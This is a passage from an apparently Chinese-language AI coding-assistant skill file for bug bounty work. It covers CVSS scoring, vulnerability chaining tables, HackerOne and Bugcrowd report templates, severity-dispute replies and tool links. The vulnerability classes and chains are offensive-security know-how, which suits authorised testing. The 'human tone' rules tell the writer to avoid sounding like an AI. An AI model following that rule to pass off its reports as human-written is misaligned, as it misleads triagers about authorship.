[ ] Remediation: 1-2 sentences of concrete fix
```

## CVSS 3.1 快速指南

| 因素 | Low (0-3.9) | Medium (4-6.9) | High (7-8.9) | Critical (9-10) |
|--------|-------------|----------------|--------------|-----------------|
| 攻击向量 | Physical | Local | Adjacent | Network |
| 权限 | High | Low | None | None |
| 用户交互 | Required | Required | None | None |
| 影响 | Partial | Partial | High | High (all 3) |

### 各漏洞类别的典型评分

| 漏洞 | 典型 CVSS | 严重性 |
|----|------|---------|
| IDOR（读取 PII） | 6.5 | Medium |
| IDOR（写/删除） | 7.5 | High |
| 鉴权绕过 -> admin | 9.8 | Critical |
| 存储型 XSS | 5.4-8.8 | Med-High |
| SQLi（数据外泄） | 8.6 | High |
| SSRF（云元数据） | 9.1 | Critical |
| 竞态条件（重复消费） | 7.5 | High |
| GraphQL 鉴权绕过 | 8.7 | High |
| JWT none 算法 | 9.1 | Critical |

---

# 总是被拒绝 -- 绝不提交这些

缺少 CSP/HSTS/安全响应头，缺少 SPF/DKIM/DMARC，单独的 GraphQL introspection，没有可用 CVE 利用的 banner/版本泄露，非敏感页面上的点击劫持，tabnabbing，CSV 注入，没有凭据外泄 PoC 的 CORS 通配符，登出 CSRF，self-XSS，单独的开放重定向，移动应用中的 OAuth client_secret，仅 DNS ping 的 SSRF，单独的 host 头注入，非关键表单缺少速率限制，登出后会话未失效，并发会话，内网 IP 泄露，混合内容，SSL 弱加密套件，单独的缺少 HttpOnly/Secure cookie 标志，失效的外部链接，接管前账户（通常），密码字段自动补全。

**N/A 会拉低你的有效率。Informative 是中性的。只提交通过 7-Question Gate 的内容。**

## 串联后才有条件成立

这些低危发现项在串联后会成为有效漏洞：

| 低危发现项 | + 利用链 | = 有效漏洞 |
|------------|---------|-------------|
| 开放重定向 | + OAuth 授权码窃取 | ATO |
| 点击劫持 | + 敏感操作 + PoC | 账户操作 |
| CORS 通配符 | + 带凭据外泄 | 数据窃取 |
| CSRF | + 敏感状态变更 | 账户接管 |
| 无速率限制 | + OTP 暴力破解 | ATO |
| SSRF（仅 DNS） | + 内网访问证明 | 内网访问 |
| Host 头注入 | + 密码重置投毒 | ATO |
| Self-XSS | + 登录 CSRF | 受害者侧存储型 XSS |

---

# 阶段 5：报告

## HackerOne 报告模板

```
Title: [Vuln Class] in [endpoint/feature] leads to [Impact]

## Summary
[2-3 sentences: what it is, where it is, what attacker can do]

## Steps To Reproduce
1. Log in as attacker (account A)
2. Send request: [paste exact request]
3. Observe: [exact response showing the bug]
4. Confirm: [what the attacker gained]

## Supporting Material
[Screenshot / video of exploitation]
[Burp Suite request/response]

## Impact
An attacker can [specific action] resulting in [specific harm].
[Quantify if possible: "This affects all X users" or "Attacker can access Y data"]

## Severity Assessment
CVSS 3.1 Score: X.X ([Severity label])
Attack Vector: Network | Complexity: Low | Privileges: None | User Interaction: None
```

## Bugcrowd 报告模板

```
Title: [Vuln] at [endpoint] -- [Impact in one line]

Bug Type: [IDOR/SSRF/XSS/etc]
Target: [URL or component]
Severity: [P1/P2/P3/P4]

Description:
[Root cause + exact location]

Reproduction:
1. [step]
2. [step]
3. [step]

Impact:
[Concrete business impact]

Fix Suggestion:
[Specific remediation]
```

## 人类语气规则（避免 AI 腔）
- 句子从影响开始，而不是漏洞名称
- 像给聪明的开发者讲解一样写，而不是教科书
- 使用“我”和主动语态：“我发现……”而不是“某个漏洞被发现……”
- 一个具体例子胜过三句抽象描述
- 不用长破折号，不用 "comprehensive/leverage/seamless/ensure"

## 报告标题公式

```
[Bug Class] in [Exact Endpoint/Feature] allows [attacker role] to [impact] [victim scope]
```

**好的标题：**
```
IDOR in /api/v2/invoices/{id} allows authenticated user to read any customer's invoice data
Missing auth on POST /api/admin/users allows unauthenticated attacker to create admin accounts
Stored XSS in profile bio field executes in admin panel -- allows privilege escalation
SSRF via image import URL parameter reaches AWS EC2 metadata service
Race condition in coupon redemption allows same code to be used unlimited times
```

**差的标题：**
```
IDOR vulnerability found
Broken access control
XSS in user input
Security issue in API
```

## 影响陈述公式（第一段）

```
An [attacker with X access level] can [exact action] by [method], resulting in [business harm].
This requires [prerequisites] and leaves [detection/reversibility].
```

## 60 秒提交前清单

```
[ ] Title follows formula: [Class] in [endpoint] allows [actor] to [impact]
[ ] First sentence states exact impact in plain English
[ ] Steps to Reproduce has exact HTTP request (copy-paste ready)
[ ] Response showing the bug is included (screenshot or response body)
[ ] Two test accounts used (not just one account testing itself)
[ ] CVSS score calculated and included
[ ] Recommended fix is one sentence (not a lecture)
[ ] No typos in the endpoint path or parameter names
[ ] Report is < 600 words (triagers skim long reports)
[ ] Severity claimed matches impact described (don't overclaim)
```

## 严重性升级话术

当赏金被降级时，用这些回应：

| 项目方说法 | 你的回应 |
|---|---|
| “需要认证” | “攻击者只需要一个免费账户（无特殊角色）” |
| “影响有限” | “影响 [N] 个用户 / [PII 类型] / [$ 金额]” |
| “已知问题” | “给我报告编号 -- 我搜索过，没找到” |
| “设计如此” | “把说明这是预期行为的文档给我看” |
| “CVSS 评分低” | “CVSS 不考虑业务影响 -- 攻击者可以窃取 [X]” |

---

# 资源

## 漏洞赏金平台
- [HackerOne Hacktivity](https://hackerone.com/hacktivity) -- 已公开披露的报告
- [Bugcrowd Crowdstream](https://bugcrowd.com/crowdstream) -- 公开的发现项
- [Intigriti Leaderboard](https://www.intigriti.com/researcher/leaderboard)

## 学习
- [PortSwigger Web Academy](https://portswigger.net/web-security) -- 免费漏洞靶场（最佳）
- [HackTricks](https://book.hacktricks.xyz) -- 攻击技术参考
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) -- Payload 参考
- [Solodit](https://solodit.cyfrin.io) -- 50K+ 可搜索的审计发现项（Web3）
- [ProjectDiscovery Chaos](https://chaos.projectdiscovery.io) -- 免费子域名数据集

## 词表
- [SecLists](https://github.com/danielmiessler/SecLists) -- 全面的词表
- [HowToHunt](https://github.com/KathanP19/HowToHunt) -- 逐步漏洞挖掘指南
- [DefaultCreds](https://github.com/ihebski/DefaultCreds-cheat-sheet) -- 默认凭据

## Payload 数据库
- [XSSHunter](https://xsshunter.trufflesecurity.com/) -- 盲 XSS 检测
- [interactsh](https://app.interactsh.com) -- OOB 回调服务器

---

# 安装（Claude Code 技能）

本技能随 Claude-BugHunter 技能包一起提供 — 请安装整个技能包，不要单独获取此文件：

```bash
# Plugin (recommended)
/plugin marketplace add elementalsouls/Claude-BugHunter
/plugin install claude-bughunter@elementalsouls

# or clone + run the installer
git clone https://github.com/elementalsouls/Claude-BugHunter.git
cd Claude-BugHunter && bash scripts/install.sh
```

之后当你询问漏洞赏金、侦察或漏洞挖掘时，本技能会自动加载。

---

## 相关技能与利用链

- **`bug-bounty`** — 当用户需要的是通用漏洞赏金指导而非工具位置。工作流原语：`bug-bounty` 是编排器，路由到主题匹配的 hunt-* 技能；本技能（`bb-local-toolkit`）回答“那次挖掘要用的工具 / 词表 / 克隆在磁盘哪里？”
- **`web2-recon`** — 当侦察需要通过具体工具调用运行时。工作流原语：本技能给出本地安装路径（例如 `~/tools/SecretFinder/.venv/bin/activate`）；`web2-recon` 是把这些工具路径串联起来的流水线。
- **`offensive-osint`** — 当作战武器库（探测、正则、词表）需要工具来执行时。工作流原语：`offensive-osint` 提供正则 / 探测；本技能提供运行它的本地 trufflehog / jhaddix / SecLists 克隆。
- **`security-arsenal`** — 当 payload 库需要工具来大规模发送 payload 时。工作流原语：`security-arsenal` 是 payload 语法；本技能给出负责投递它们的 ffuf / dalfox / ghauri 安装位置。
- **`bb-methodology`** — 当阶段 1（侦察）或阶段 3（发现）需要路由工具时。工作流原语：`bb-methodology` 的“Tool Routing by Phase”表是通用的；本技能把抽象的工具名解析为具体的本地路径。
